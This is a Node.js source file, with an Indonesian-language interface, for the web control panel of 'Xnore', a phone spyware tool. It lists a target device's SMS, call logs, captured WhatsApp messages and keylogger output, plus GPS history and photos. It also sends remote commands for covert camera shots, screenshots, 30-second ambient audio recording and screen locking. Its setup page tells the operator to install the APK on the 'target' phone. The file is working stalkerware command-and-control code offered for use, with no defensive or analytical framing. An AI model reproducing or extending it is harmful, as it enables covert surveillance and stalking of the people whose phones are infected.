const esc = s => String(s ?? '').replace(/[<>&"]/g, c => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;', '"': '&quot;' }[c]));
const when = t => t ? new Date(Number(t)).toLocaleString('id-ID', { hour: '2-digit', minute: '2-digit', day: '2-digit', month: '2-digit' }) : '-';
const ago = t => {
  const m = Math.round((Date.now() - new Date(t).getTime()) / 60000);
  if (m < 1) return 'baru saja';
  if (m < 60) return m + ' mnt lalu';
  if (m < 1440) return Math.round(m / 60) + ' jam lalu';
  return Math.round(m / 1440) + ' hari lalu';
};

const CSS = `
*{box-sizing:border-box}
body{margin:0;font:13px/1.5 system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;background:#eef1f6;color:#111827}
.wrap{display:flex;min-height:100vh;max-width:940px;margin:0 auto;background:#fff}
aside{width:180px;flex:0 0 180px;background:#16233a;padding:12px 0}
.brand{display:flex;align-items:center;gap:8px;padding:0 14px 14px;color:#fff;font-weight:600;font-size:16px}
.mark{width:24px;height:24px;border-radius:6px;background:#2b7cff;display:grid;place-items:center;font-size:13px;font-weight:700}
.nav b{display:block;padding:9px 14px 4px;font-size:9px;letter-spacing:.9px;color:#5d718e;text-transform:uppercase}
.nav a{display:flex;align-items:center;gap:8px;padding:7px 14px;color:#9fb0c8;text-decoration:none;font-size:12px;border-left:2px solid transparent}
.nav a.on{background:#2b7cff26;border-left-color:#2b7cff;color:#fff}
main{flex:1;min-width:0}
.top{display:flex;flex-wrap:wrap;gap:6px;align-items:center;padding:9px 12px;border-bottom:1px solid #e3e7ee;background:#f5f7fa}
select{font:inherit;font-size:11.5px;padding:5px 7px;border:1px solid #e3e7ee;border-radius:6px;background:#fff;max-width:200px}
.pill{font-size:10px;padding:3px 8px;border-radius:20px;border:1px solid #e3e7ee;color:#6b7280;display:inline-flex;gap:4px;align-items:center}
.pill.live{color:#0e8f6e;border-color:#0e8f6e55;background:#0e8f6e12}
.pill.warn{color:#b45309;border-color:#b4530955;background:#b4530912}
.trial{display:flex;align-items:center;gap:8px;padding:7px 12px;background:#fff7e6;border-bottom:1px solid #ffe0a3;font-size:10.5px;color:#8a5a00}
.trial b{margin-left:auto;border:1px solid #d9a13a;border-radius:5px;padding:2px 8px;font-weight:400;background:#fff}
.view{padding:14px}
h1{font-size:16px;margin:0 0 3px;font-weight:600}
.sub{font-size:11.5px;color:#6b7280;margin-bottom:14px}
h2{font-size:10px;letter-spacing:.8px;text-transform:uppercase;color:#6b7280;margin:18px 0 7px;font-weight:600}
.cards{display:grid;grid-template-columns:repeat(3,1fr);gap:8px}
.card{border:1px solid #e3e7ee;border-radius:9px;padding:10px;background:#f5f7fa}
.card span{display:block;font-size:10px;color:#6b7280;margin-bottom:2px}
.card b{font-size:19px;font-weight:600}
table{width:100%;border-collapse:collapse;font-size:12px}
td,th{padding:8px 4px;border-bottom:1px solid #eef1f6;vertical-align:top;text-align:left}
.m{color:#6b7280;font-size:10.5px}
.mono{font-family:ui-monospace,Menlo,monospace;font-size:11px}
.tag{font-size:9.5px;padding:1px 6px;border-radius:4px;border:1px solid #e3e7ee;color:#6b7280;white-space:nowrap}
.tag.in{color:#0e8f6e;border-color:#0e8f6e44;background:#0e8f6e10}
.tag.out{color:#2b7cff;border-color:#2b7cff44;background:#2b7cff10}
.tag.miss{color:#dc2626;border-color:#dc262644;background:#dc262610}
.feed{display:flex;flex-direction:column}
.fi{display:flex;gap:9px;padding:9px 0;border-bottom:1px solid #eef1f6;font-size:12px}
.fi i{font-style:normal;width:16px;color:#2b7cff}
.fi span{display:block;font-size:10.5px;color:#6b7280}
.grid{display:grid;grid-template-columns:repeat(4,1fr);gap:7px}
.grid a{aspect-ratio:1;border-radius:8px;overflow:hidden;border:1px solid #e3e7ee;display:block}
.grid img{width:100%;height:100%;object-fit:cover}
.cmds{display:grid;grid-template-columns:1fr 1fr;gap:7px}
.btn{display:block;text-align:center;font:inherit;font-size:11.5px;padding:9px;border-radius:7px;border:1px solid #2b7cff;background:#2b7cff12;color:#1d5fd6;text-decoration:none}
.klog{background:#0d1117;border-radius:8px;padding:10px;font-family:ui-monospace,monospace;font-size:11px;color:#8ee6a8;line-height:1.8}
.klog b{color:#5aa9ff;font-weight:400}
.klog em{color:#6b7d8f;font-style:normal}
.row{display:flex;justify-content:space-between;gap:10px;padding:9px 0;border-bottom:1px solid #eef1f6;font-size:12px}
.empty{padding:22px;text-align:center;color:#6b7280;border:1px dashed #e3e7ee;border-radius:9px;font-size:12px}
@media(max-width:560px){
 .wrap{flex-direction:column}
 aside{width:auto;flex:none;padding:8px 0 0}
 .nav{display:flex;overflow-x:auto;gap:1px;padding:0 6px 6px}
 .nav b{display:none}
 .nav a{border-left:0;border-bottom:2px solid transparent;white-space:nowrap;padding:7px 9px;font-size:11.5px}
 .nav a.on{border-bottom-color:#2b7cff;background:#2b7cff12}
 .grid{grid-template-columns:repeat(3,1fr)}
}
`;

const NAV = [
  ['Monitor', [['dash', '▦', 'Dashboard'], ['sms', '✉', 'SMS'], ['calls', '☎', 'Log panggilan'], ['wa', '◉', 'WhatsApp'], ['key', '⌨', 'Keylogger']]],
  ['Lokasi', [['gps', '◈', 'GPS live']]],
  ['Media', [['photos', '▣', 'Galeri foto'], ['live', '◐', 'Layar live'], ['files', '❐', 'Berkas']]],
  ['Alat', [['cmd', '⌘', 'Perintah jauh'], ['set', '⚙', 'Pengaturan']]]
];

function shell(key, dev, devs, view, body) {
  const online = Date.now() - new Date(dev.last_seen).getTime() < 300000;
  const nav = NAV.map(([grup, items]) => '<b>' + grup + '</b>' + items.map(([v, ic, lb]) =>
    '<a href="/panel?key=' + key + '&d=' + dev.id + '&v=' + v + '" class="' + (view === v ? 'on' : '') + '"><span>' + ic + '</span>' + lb + '</a>'
  ).join('')).join('');

  const opts = devs.map(d => '<option value="' + d.id + '"' + (d.id === dev.id ? ' selected' : '') + '>' +
    esc(d.model || 'perangkat') + ' — ' + esc((d.device_id || '').slice(0, 6)) + '</option>').join('');

  return '<!doctype html><meta charset=utf-8><meta name=viewport content="width=device-width,initial-scale=1">' +
    '<title>Xnore · control panel</title><style>' + CSS + '</style>' +
    '<div class="wrap"><aside><div class="brand"><span class="mark">X</span> Xnore</div><div class="nav">' + nav + '</div></aside>' +
    '<main><div class="top"><select onchange="location=\'/panel?key=' + key + '&d=\'+this.value+\'&v=' + view + '\'">' + opts + '</select>' +
    '<span class="pill ' + (online ? 'live' : 'warn') + '">' + (online ? '● online' : '● offline') + '</span>' +
    '<span class="pill">▮ ' + (dev.battery ?? '?') + '%</span>' +
    '<span class="pill">' + esc(ago(dev.last_seen)) + '</span></div>' +
    '<div class="trial">Trial · server aktif <a href="/panel/cmd?key=' + key + '&device=' + dev.id + '&code=WAKE&v=' + view + '" style="margin-left:auto;text-decoration:none">⚡ bangunkan</a> <b>upgrade</b></div>' +
    '<div class="view">' + body + '</div></main></div>';
}

async function viewBody(view, dev, key, q) {
  const H = (t, s) => '<h1>' + t + '</h1><div class="sub">' + s + '</div>';
  const none = t => '<div class="empty">' + t + '</div>';
  const extra = await require('./panel2').render(view, dev, key, q, arguments[4]);
  if (extra) return extra;

  if (view === 'dash') {
    const s = await q('SELECT count(*) n FROM sms WHERE device=$1', [dev.id]);
    const c = await q('SELECT count(*) n FROM calls WHERE device=$1', [dev.id]);
    const f = await q('SELECT count(*) n FROM files WHERE device=$1', [dev.id]);
    const sms = await q('SELECT address, body, ts FROM sms WHERE device=$1 ORDER BY id DESC LIMIT 3', [dev.id]);
    const calls = await q('SELECT number, duration, ts FROM calls WHERE device=$1 ORDER BY id DESC LIMIT 2', [dev.id]);
    const loc = (await q('SELECT lat, lng, ts FROM locations WHERE device=$1 ORDER BY id DESC LIMIT 1', [dev.id])).rows[0];

    let feed = '';
    sms.rows.forEach(r => { feed += '<div class="fi"><i>✉</i><div>' + esc(r.address) + '<span>' + when(r.ts) + ' · ' + esc(r.body || '') + '</span></div></div>'; });
    calls.rows.forEach(r => { feed += '<div class="fi"><i>☎</i><div>' + esc(r.number) + '<span>' + when(r.ts) + ' · ' + r.duration + 's</span></div></div>'; });
    if (!feed) feed = none('Belum ada aktivitas');

    let pos = none('Belum ada data lokasi');
    if (loc) {
      pos = '<div class="row"><div class="mono">' + loc.lat.toFixed(5) + ', ' + loc.lng.toFixed(5) + '</div><div class="m">' + when(loc.ts) + '</div></div>' +
        '<div class="cmds" style="margin-top:8px"><a class="btn" href="https://maps.google.com/?q=' + loc.lat + ',' + loc.lng + '" target=_blank>Buka peta</a>' +
        '<a class="btn" href="/panel?key=' + key + '&d=' + dev.id + '&v=gps">Semua lokasi</a></div>';
    }

    return H('Ringkasan perangkat', esc(dev.model || '-') + ' · terdaftar ' + when(dev.created_at)) +
      '<div class="cards"><div class="card"><span>SMS</span><b>' + s.rows[0].n + '</b></div>' +
      '<div class="card"><span>Panggilan</span><b>' + c.rows[0].n + '</b></div>' +
      '<div class="card"><span>Foto</span><b>' + f.rows[0].n + '</b></div></div>' +
      '<h2>Aktivitas terbaru</h2><div class="feed">' + feed + '</div>' +
      '<h2>Posisi terakhir</h2>' + pos;
  }

  if (view === 'sms') {
    const r = await q('SELECT * FROM sms WHERE device=$1 ORDER BY id DESC LIMIT 80', [dev.id]);
    if (!r.rowCount) return H('SMS', 'Pesan masuk dan keluar') + none('Belum ada SMS');
    let t = '';
    r.rows.forEach(s => { t += '<tr><td class="m" style="width:90px">' + esc(s.address) + '<br>' + when(s.ts) + '</td><td>' + esc(s.body) + '</td></tr>'; });
    return H('SMS', r.rowCount + ' pesan terakhir') + '<table>' + t + '</table>';
  }

  if (view === 'calls') {
    const r = await q('SELECT * FROM calls WHERE device=$1 ORDER BY id DESC LIMIT 80', [dev.id]);
    if (!r.rowCount) return H('Log panggilan', 'Durasi dan waktu panggilan') + none('Belum ada panggilan');
    let t = '';
    r.rows.forEach(c => {
      const lb = c.type === 1 ? 'in' : c.type === 2 ? 'out' : 'miss';
      const tx = c.type === 1 ? 'masuk' : c.type === 2 ? 'keluar' : 'tak terjawab';
      t += '<tr><td style="width:80px"><span class="tag ' + lb + '">' + tx + '</span></td><td class="mono">' + esc(c.number) +
        '</td><td class="m">' + c.duration + 's</td><td class="m">' + when(c.ts) + '</td></tr>';
    });
    return H('Log panggilan', r.rowCount + ' panggilan terakhir') + '<table>' + t + '</table>';
  }

  if (view === 'wa') {
    const r = await q('SELECT * FROM chats WHERE device=$1 ORDER BY id DESC LIMIT 100', [dev.id]);
    if (!r.rowCount) return H('WhatsApp', 'Chat dari notifikasi') + none('Belum ada chat tertangkap');
    let t = '';
    r.rows.forEach(c => { t += '<tr><td class="m" style="width:90px">' + esc(c.sender) + '<br>' + when(c.ts) + '</td><td>' + esc(c.text) + '</td></tr>'; });
    return H('WhatsApp', r.rowCount + ' pesan') + '<table>' + t + '</table>';
  }

  if (view === 'key') {
    const r = await q('SELECT * FROM keylogs WHERE device=$1 ORDER BY id DESC LIMIT 120', [dev.id]);
    if (!r.rowCount) return H('Keylogger', 'Setiap ketukan keyboard') + none('Belum ada ketikan');
    let t = '';
    r.rows.forEach(k => { t += '<div><em>' + when(k.ts) + '</em> <b>[' + esc(k.app) + ']</b> ' + esc(k.text) + '</div>'; });
    return H('Keylogger', 'Streaming langsung') + '<div class="klog">' + t + '</div>';
  }

  if (view === 'gps') {
    const r = await q('SELECT * FROM locations WHERE device=$1 ORDER BY id DESC LIMIT 100', [dev.id]);
    if (!r.rowCount) return H('GPS live', 'Riwayat koordinat') + none('Belum ada koordinat');
    const l = r.rows[0];
    let t = '';
    r.rows.forEach(x => { t += '<tr><td class="m" style="width:90px">' + when(x.ts) + '</td><td><a class="mono" href="https://maps.google.com/?q=' + x.lat + ',' + x.lng + '" target=_blank>' + x.lat.toFixed(5) + ', ' + x.lng.toFixed(5) + '</a></td></tr>'; });
    return H('GPS live', 'Riwayat posisi perangkat') +
      '<div class="cards"><div class="card"><span>Latitude</span><b style="font-size:13px">' + l.lat.toFixed(5) + '</b></div>' +
      '<div class="card"><span>Longitude</span><b style="font-size:13px">' + l.lng.toFixed(5) + '</b></div>' +
      '<div class="card"><span>Akurasi</span><b style="font-size:13px">' + Math.round(l.acc || 0) + ' m</b></div></div>' +
      '<div class="cmds" style="margin-top:10px"><a class="btn" href="https://maps.google.com/?q=' + l.lat + ',' + l.lng + '" target=_blank>Buka peta</a>' +
      '<a class="btn" href="/panel/cmd?key=' + key + '&device=' + dev.id + '&code=LOCATE&v=gps">Minta posisi baru</a></div>' +
      '<h2>Riwayat</h2><table>' + t + '</table>';
  }

  if (view === 'photos') {
    const r = await q('SELECT id FROM files WHERE device=$1 ORDER BY id DESC LIMIT 60', [dev.id]);
    if (!r.rowCount) return H('Galeri foto & screenshot', 'Foto kamera dan tangkapan layar') + none('Belum ada berkas');
    let t = '';
    r.rows.forEach(f => { t += '<a href="/files/' + f.id + '" target=_blank><img src="/files/' + f.id + '" loading=lazy></a>'; });
    return H('Galeri foto & screenshot', r.rowCount + ' berkas') + '<div class="grid">' + t + '</div>';
  }

  if (view === 'cmd') {
    const cmds = [['SCREENSHOT', 'Screenshot layar'], ['CAMERA_FRONT', 'Foto kamera depan'], ['CAMERA_BACK', 'Foto kamera belakang'],
      ['AMBIENT_30', 'Dengar 30 detik'], ['LOCATE', 'Ambil lokasi'], ['LOCK', 'Kunci layar']];
    let b = '';
    cmds.forEach(c => { b += '<a class="btn" href="/panel/cmd?key=' + key + '&device=' + dev.id + '&code=' + c[0] + '&v=cmd">' + c[1] + '</a>'; });
    const log = await q('SELECT * FROM commands WHERE device=$1 ORDER BY id DESC LIMIT 12', [dev.id]);
    let t = '';
    log.rows.forEach(c => { t += '<tr><td class="mono">' + esc(c.code) + '</td><td class="m">' + (c.sent_at ? 'terkirim ' + when(c.sent_at) : 'menunggu') + '</td></tr>'; });
    return H('Perintah jauh', 'Dikirim pada siklus sinkron berikutnya') + '<div class="cmds">' + b + '</div>' +
      '<h2>Riwayat perintah</h2>' + (log.rowCount ? '<table>' + t + '</table>' : none('Belum ada perintah'));
  }

  const all = await q('SELECT * FROM devices ORDER BY last_seen DESC');
  let t = '';
  all.rows.forEach(d => { t += '<tr><td>' + esc(d.model || '-') + '</td><td class="mono">' + esc((d.device_id || '').slice(0, 8)) + '</td><td class="m">' + ago(d.last_seen) + '</td></tr>'; });
  return H('Pengaturan perangkat', 'Info perangkat terdaftar') +
    '<div class="row"><div>Nama</div><div class="m">' + esc(dev.model || '-') + '</div></div>' +
    '<div class="row"><div>ID</div><div class="mono">' + esc(dev.device_id) + '</div></div>' +
    '<div class="row"><div>Baterai</div><div class="m">' + (dev.battery ?? '?') + '%</div></div>' +
    '<div class="row"><div>Terakhir terlihat</div><div class="m">' + ago(dev.last_seen) + '</div></div>' +
    '<h2>Semua perangkat</h2><table>' + t + '</table>';
}

function denied() {
  return '<!doctype html><meta name=viewport content="width=device-width">' +
    '<div style="font:14px system-ui;padding:24px">Kunci salah atau kosong. Buka dengan <code>?key=KUNCI</code></div>';
}

function emptyPage() {
  return '<!doctype html><meta name=viewport content="width=device-width"><style>' + CSS + '</style>' +
    '<div class="view" style="max-width:420px;margin:40px auto"><h1>Xnore</h1>' +
    '<div class="sub">Server siap. Belum ada perangkat yang mendaftar.</div>' +
    '<div class="empty">Pasang APK di HP target, lalu buka dan tekan Aktifkan.</div></div>';
}

module.exports = { shell, viewBody, denied, emptyPage };
